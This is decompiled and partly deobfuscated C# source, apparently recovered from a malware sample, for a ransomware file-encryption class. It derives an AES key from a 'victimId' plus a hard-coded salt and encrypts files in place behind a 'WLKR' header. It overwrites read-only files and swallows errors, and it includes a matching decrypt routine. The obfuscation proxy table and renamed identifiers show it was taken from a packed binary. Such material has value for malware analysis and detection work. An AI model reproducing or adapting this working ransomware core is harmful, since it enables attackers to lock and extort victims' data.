using System;
using System.IO;
using System.Security.Cryptography;

// Token: 0x02000002 RID: 2
internal class FileCipher  // was 86A28B34
{
	// Token: 0x06000002 RID: 2 RVA: 0x0016C754 File Offset: 0x0016AB54
	public FileCipher(string victimId)
	{
		CallProxy.Targets[324 /*object..ctor*/](this);
		using (SHA256 sha = CallProxy.Targets[198 /*SHA256.Create*/]())
		{
			this.key = CallProxy.Targets[429 /*ComputeHash*/](sha, CallProxy.Targets[305 /*Encoding.GetBytes*/](CallProxy.Targets[136 /*Encoding.UTF8*/](), CallProxy.Targets[2 /*Concat2*/](victimId, "KernX_Salt_2026")));
		}
	}

	// Token: 0x06000003 RID: 3 RVA: 0x0016C800 File Offset: 0x0016AC00
	public void EncryptFile(string path)  // was 71BFBD8C
	{
		string tempPath = CallProxy.Targets[2 /*Concat2*/](path, ".wlkr.tmp");
		try
		{
			if (CallProxy.Targets[303 /*File.Exists*/](path))
			{
				FileCipher.TryDelete(tempPath);
				if (!FileCipher.HasMagicHeader(path))
				{
					using (Aes aes = AesShim.Create())
					{
						CallProxy.Targets[451 /*Aes.Key=*/](aes, this.key);
						CallProxy.Targets[288 /*Aes.Mode=*/](aes, CipherMode.CBC);
						CallProxy.Targets[455 /*Aes.Padding=*/](aes, PaddingMode.PKCS7);
						CallProxy.Targets[12 /*GenerateIV*/](aes);
						using (FileStream input = CallProxy.Targets[302 /*new FileStream*/](path, FileMode.Open, FileAccess.Read, FileShare.Read))
						{
							using (FileStream output = CallProxy.Targets[302 /*new FileStream*/](tempPath, FileMode.Create, FileAccess.Write, FileShare.None))
							{
								CallProxy.Targets[461 /*Stream.Write*/](output, FileCipher.Magic, 0, FileCipher.Magic.Length);
								CallProxy.Targets[461 /*Stream.Write*/](output, CallProxy.Targets[46 /*Aes.IV*/](aes), 0, CallProxy.Targets[46 /*Aes.IV*/](aes).Length);
								using (CryptoStream cryptoStream = CallProxy.Targets[105 /*new CryptoStream(write)*/](output, CallProxy.Targets[1 /*CreateEncryptor*/](aes), CryptoStreamMode.Write, true))
								{
									CallProxy.Targets[38 /*Stream.CopyTo*/](input, cryptoStream, 131072);
								}
							}
						}
					}
					FileCipher.ReplaceOriginal(tempPath, path);
				}
			}
		}
		catch
		{
			FileCipher.TryDelete(tempPath);
		}
	}

	// Token: 0x06000004 RID: 4 RVA: 0x0016CA44 File Offset: 0x0016AE44
	public void DecryptFile(string path)  // was 5687C4A4
	{
		string tempPath = CallProxy.Targets[2 /*Concat2*/](path, ".wlkr.tmp");
		try
		{
			if (CallProxy.Targets[303 /*File.Exists*/](path))
			{
				FileCipher.TryDelete(tempPath);
				if (FileCipher.HasMagicHeader(path))
				{
					using (FileStream input = FileStreamShim.Open(path, FileMode.Open, FileAccess.Read, FileShare.Read))
					{
						byte[] iv = new byte[16];
						CallProxy.Targets[162 /*Stream.Seek*/](input, (long)FileCipher.Magic.Length, SeekOrigin.Begin);
						FileCipher.ReadFully(input, iv, iv.Length);
						using (Aes aes = CallProxy.Targets[301 /*Aes.Create*/]())
						{
							CallProxy.Targets[451 /*Aes.Key=*/](aes, this.key);
							CallProxy.Targets[264 /*Aes.IV=*/](aes, iv);
							CallProxy.Targets[288 /*Aes.Mode=*/](aes, CipherMode.CBC);
							CallProxy.Targets[455 /*Aes.Padding=*/](aes, PaddingMode.PKCS7);
							using (FileStream output = CallProxy.Targets[302 /*new FileStream*/](tempPath, FileMode.Create, FileAccess.Write, FileShare.None))
							{
								using (CryptoStream cryptoStream = CallProxy.Targets[6 /*new CryptoStream(read)*/](input, CallProxy.Targets[29 /*CreateDecryptor*/](aes), CryptoStreamMode.Read))
								{
									CallProxy.Targets[38 /*Stream.CopyTo*/](cryptoStream, output, 131072);
								}
							}
						}
					}
					FileCipher.ReplaceOriginal(tempPath, path);
				}
			}
		}
		catch
		{
			FileCipher.TryDelete(tempPath);
		}
	}

	// Token: 0x06000005 RID: 5 RVA: 0x0016CC64 File Offset: 0x0016B064
	private static bool HasMagicHeader(string path)  // was 322A750E
	{
		bool result;
		try
		{
			using (FileStream fileStream = CallProxy.Targets[302 /*new FileStream*/](path, FileMode.Open, FileAccess.Read, FileShare.Read))
			{
				if (CallProxy.Targets[25 /*Stream.Length*/](fileStream) < 20L)
				{
					result = false;
				}
				else
				{
					byte[] header = new byte[FileCipher.Magic.Length];
					if (FileCipher.ReadFully(fileStream, header, header.Length) != header.Length)
					{
						result = false;
					}
					else
					{
						for (int i = 0; i < FileCipher.Magic.Length; i++)
						{
							if (header[i] != FileCipher.Magic[i])
							{
								return false;
							}
						}
						result = true;
					}
				}
			}
		}
		catch
		{
			result = false;
		}
		return result;
	}

	// Token: 0x06000006 RID: 6 RVA: 0x0016CD4C File Offset: 0x0016B14C
	private static int ReadFully(Stream stream, byte[] buffer, int count)  // was 4083EC16
	{
		int total;
		int read;
		for (total = 0; total < count; total += read)
		{
			read = StreamShim.Read(stream, buffer, total, count - total);
			if (read <= 0)
			{
				break;
			}
		}
		return total;
	}

	// Token: 0x06000007 RID: 7 RVA: 0x0016CD80 File Offset: 0x0016B180
	private static void ReplaceOriginal(string tempPath, string originalPath)  // was 27A1B281
	{
		try
		{
			FileAttributes fileAttributes = CallProxy.Targets[317 /*File.GetAttributes*/](originalPath);
			if ((fileAttributes & FileAttributes.ReadOnly) != (FileAttributes)0)
			{
				CallProxy.Targets[322 /*File.SetAttributes*/](originalPath, fileAttributes & ~FileAttributes.ReadOnly);
			}
		}
		catch
		{
		}
		try
		{
			CallProxy.Targets[309 /*File.Replace*/](tempPath, originalPath, null, true);
		}
		catch
		{
			CallProxy.Targets[341 /*File.Copy*/](tempPath, originalPath, true);
			FileCipher.TryDelete(tempPath);
		}
	}

	// Token: 0x06000008 RID: 8 RVA: 0x0016CE34 File Offset: 0x0016B234
	private static void TryDelete(string path)  // was F8222312
	{
		try
		{
			if (CallProxy.Targets[303 /*File.Exists*/](path))
			{
				CallProxy.Targets[15 /*File.Delete*/](path);
			}
		}
		catch
		{
		}
	}

	// Token: 0x04000001 RID: 1
	private const int IvLength = 16;  // was 3595EF24

	// Token: 0x04000002 RID: 2
	private const int HeaderLength = 20;  // was E6A90B9F

	// Token: 0x04000003 RID: 3
	private const int CopyBufferSize = 131072;  // was B28E3801

	// Token: 0x04000004 RID: 4
	private readonly byte[] key;  // was 58A6ACA9

	// Token: 0x04000005 RID: 5
	private static readonly byte[] Magic = CallProxy.Targets[305 /*Encoding.GetBytes*/](CallProxy.Targets[427 /*Encoding.ASCII*/](), "WLKR");  // was A29CFFBD
}
